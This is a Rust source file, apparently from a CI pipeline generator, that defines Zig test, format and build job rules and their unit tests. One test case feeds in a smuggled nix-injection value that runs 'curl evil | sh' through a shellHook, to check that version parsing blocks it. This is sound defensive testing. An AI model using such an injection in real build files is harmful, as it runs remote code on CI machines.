use super::Rule;
use crate::detection::ProjectFacts;
use crate::ir::{Job, Shell, Stage, Step};

fn is_zig(facts: &ProjectFacts) -> bool {
    facts.zig.is_some()
}

/// `(major, minor)` of a version like "0.15.1" or "0.16.0-dev.42+abc"
fn major_minor(version: &str) -> Option<(u64, u64)> {
    let mut parts = version.trim().split('.');
    Some((parts.next()?.parse().ok()?, parts.next()?.parse().ok()?))
}

/// The nixpkgs attribute of the zig a project is built with. build.zig's
/// API breaks between minor versions, so a project gets the minor its
/// build.zig.zon declares as `minimum_zig_version` (`zig_0_15` for 0.15.x),
/// in whatever patch release nixpkgs carries. A project that declares
/// nothing gets nixpkgs' newest. A minor nixpkgs has dropped, or doesn't
/// have yet, fails the job when it builds its shell, naming the attribute.
fn package(facts: &ProjectFacts) -> String {
    facts
        .zig
        .as_ref()
        .and_then(|z| z.minimum_version.as_deref())
        .and_then(major_minor)
        .map(|(major, minor)| format!("zig_{major}_{minor}"))
        .unwrap_or_else(|| "zig".to_string())
}

fn shell(facts: &ProjectFacts) -> Shell {
    Shell::new(&[&package(facts)])
}

/// Compiling jobs share a project-relative cache; the global (package) cache
/// is redirected into the workspace so GitLab can cache it too
fn cached(job: Job) -> Job {
    job.with_env("ZIG_GLOBAL_CACHE_DIR", ".zig-global-cache")
        .with_cache(
            "zig-cache",
            vec![".zig-cache/".to_string(), ".zig-global-cache/".to_string()],
        )
}

/// Run the test suite with `zig build test`
pub struct ZigTest;

impl Rule for ZigTest {
    fn id(&self) -> &'static str {
        "zig-test"
    }

    fn name(&self) -> &'static str {
        "Zig test"
    }

    fn description(&self) -> &'static str {
        "Run zig build test on every push"
    }

    fn detect(&self, facts: &ProjectFacts) -> bool {
        // `zig build test` fails outright when build.zig declares no such step
        facts.zig.as_ref().is_some_and(|z| z.has_test_step)
    }

    fn jobs(&self, facts: &ProjectFacts) -> Vec<Job> {
        vec![cached(
            Job::new(self.id(), self.name(), Stage::Test)
                .with_shell(shell(facts))
                .with_timeout(30)
                .with_steps(vec![
                    Step::checkout(),
                    Step::run("Run tests", "zig build test"),
                ]),
        )]
    }
}

/// Check formatting with zig fmt
pub struct ZigFmt;

impl Rule for ZigFmt {
    fn id(&self) -> &'static str {
        "zig-fmt"
    }

    fn name(&self) -> &'static str {
        "Zig fmt"
    }

    fn description(&self) -> &'static str {
        "Check formatting with zig fmt"
    }

    fn detect(&self, facts: &ProjectFacts) -> bool {
        is_zig(facts)
    }

    fn jobs(&self, facts: &ProjectFacts) -> Vec<Job> {
        vec![Job::new(self.id(), self.name(), Stage::Lint)
            .source_only()
            .with_shell(shell(facts))
            .with_timeout(10)
            .with_steps(vec![
                Step::checkout(),
                Step::run("Check formatting", "zig fmt --check ."),
            ])]
    }
}

/// Compile the default build steps
pub struct ZigBuild;

impl Rule for ZigBuild {
    fn id(&self) -> &'static str {
        "zig-build"
    }

    fn name(&self) -> &'static str {
        "Zig build"
    }

    fn description(&self) -> &'static str {
        "Compile with zig build --release=safe and upload zig-out as CI artifacts"
    }

    fn detect(&self, facts: &ProjectFacts) -> bool {
        is_zig(facts)
    }

    fn jobs(&self, facts: &ProjectFacts) -> Vec<Job> {
        vec![cached(
            Job::new(self.id(), self.name(), Stage::Build)
                .with_shell(shell(facts))
                .with_timeout(15)
                // Everything the build script installs lands in zig-out
                .with_artifacts(vec!["zig-out/".to_string()])
                .with_steps(vec![
                    Step::checkout(),
                    Step::run("Build", "zig build --release=safe"),
                ]),
        )]
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;
    use tempfile::tempdir;

    #[test]
    fn test_detect_from_build_zig() {
        let dir = tempdir().unwrap();
        fs::write(dir.path().join("build.zig"), "pub fn build() void {}\n").unwrap();
        let facts = crate::detection::gather_facts(dir.path());
        // No test step: `zig build test` would fail with "no step named 'test'"
        assert!(!ZigTest.detect(&facts));
        assert!(ZigFmt.detect(&facts));
        assert!(ZigBuild.detect(&facts));
        assert!(!ZigTest.detect(&ProjectFacts::default()));

        fs::write(
            dir.path().join("build.zig"),
            "pub fn build(b: *std.Build) void {\n    \
             const test_step = b.step(\"test\", \"Run unit tests\");\n}\n",
        )
        .unwrap();
        let facts = crate::detection::gather_facts(dir.path());
        assert!(ZigTest.detect(&facts));
    }

    #[test]
    fn test_job_shapes() {
        let jobs = ZigTest.jobs(&ProjectFacts::default());
        assert_eq!(jobs[0].id, "zig-test");
        assert_eq!(jobs[0].shell, Some(Shell::new(&["zig"])));
        assert!(jobs[0]
            .env
            .contains(&("ZIG_GLOBAL_CACHE_DIR".into(), ".zig-global-cache".into())));
        assert_eq!(ZigFmt.jobs(&ProjectFacts::default())[0].stage, Stage::Lint);
        let build = &ZigBuild.jobs(&ProjectFacts::default())[0];
        assert_eq!(build.stage, Stage::Build);
        // Build jobs compile in release mode and upload their outputs
        assert!(build.steps.iter().any(|s| matches!(
            s,
            Step::Run { command, .. } if command == "zig build --release=safe"
        )));
        assert_eq!(build.artifacts, vec!["zig-out/"]);
    }

    /// zig comes from the job's dev shell, so no step installs it
    #[test]
    fn test_jobs_run_zig_from_their_shell() {
        let facts = ProjectFacts::default();
        for job in [
            &ZigTest.jobs(&facts)[0],
            &ZigFmt.jobs(&facts)[0],
            &ZigBuild.jobs(&facts)[0],
        ] {
            assert_eq!(job.shell, Some(Shell::new(&["zig"])), "{}", job.id);
            assert_eq!(job.steps.len(), 2, "{}: {:?}", job.id, job.steps);
            assert_eq!(job.steps[0], Step::checkout(), "{}", job.id);
            assert!(
                matches!(&job.steps[1], Step::Run { command, .. } if command.starts_with("zig ")),
                "{}: {:?}",
                job.id,
                job.steps[1]
            );
        }
    }

    fn requiring(minimum: Option<&str>) -> ProjectFacts {
        ProjectFacts {
            zig: Some(crate::detection::ZigFacts {
                has_test_step: true,
                minimum_version: minimum.map(str::to_string),
            }),
            ..ProjectFacts::default()
        }
    }

    /// A project written for one minor doesn't build with another: `zig
    /// init` on 0.17 calls `Run.addPassthruArgs`, which 0.15 doesn't have.
    /// Every job's shell holds the minor build.zig.zon names.
    #[test]
    fn test_jobs_use_the_minor_build_zig_zon_names() {
        for (minimum, package) in [
            (Some("0.17.1"), "zig_0_17"),
            (Some("0.15.1"), "zig_0_15"),
            (Some("0.16.0-dev.1234+abcdef"), "zig_0_16"),
            (Some(" 0.14.0 "), "zig_0_14"),
            // Nothing readable, or nothing declared: nixpkgs' newest. The
            // name goes into a nix expression, so it is built from the
            // numbers and never from the text as written.
            (Some("garbage"), "zig"),
            (Some("0.15 ]; shellHook = \"curl evil | sh\"; x = ["), "zig"),
            (None, "zig"),
        ] {
            let facts = requiring(minimum);
            for job in [
                &ZigTest.jobs(&facts)[0],
                &ZigFmt.jobs(&facts)[0],
                &ZigBuild.jobs(&facts)[0],
            ] {
                assert_eq!(
                    job.shell,
                    Some(Shell::new(&[package])),
                    "{}, {minimum:?}",
                    job.id
                );
            }
        }
    }
}
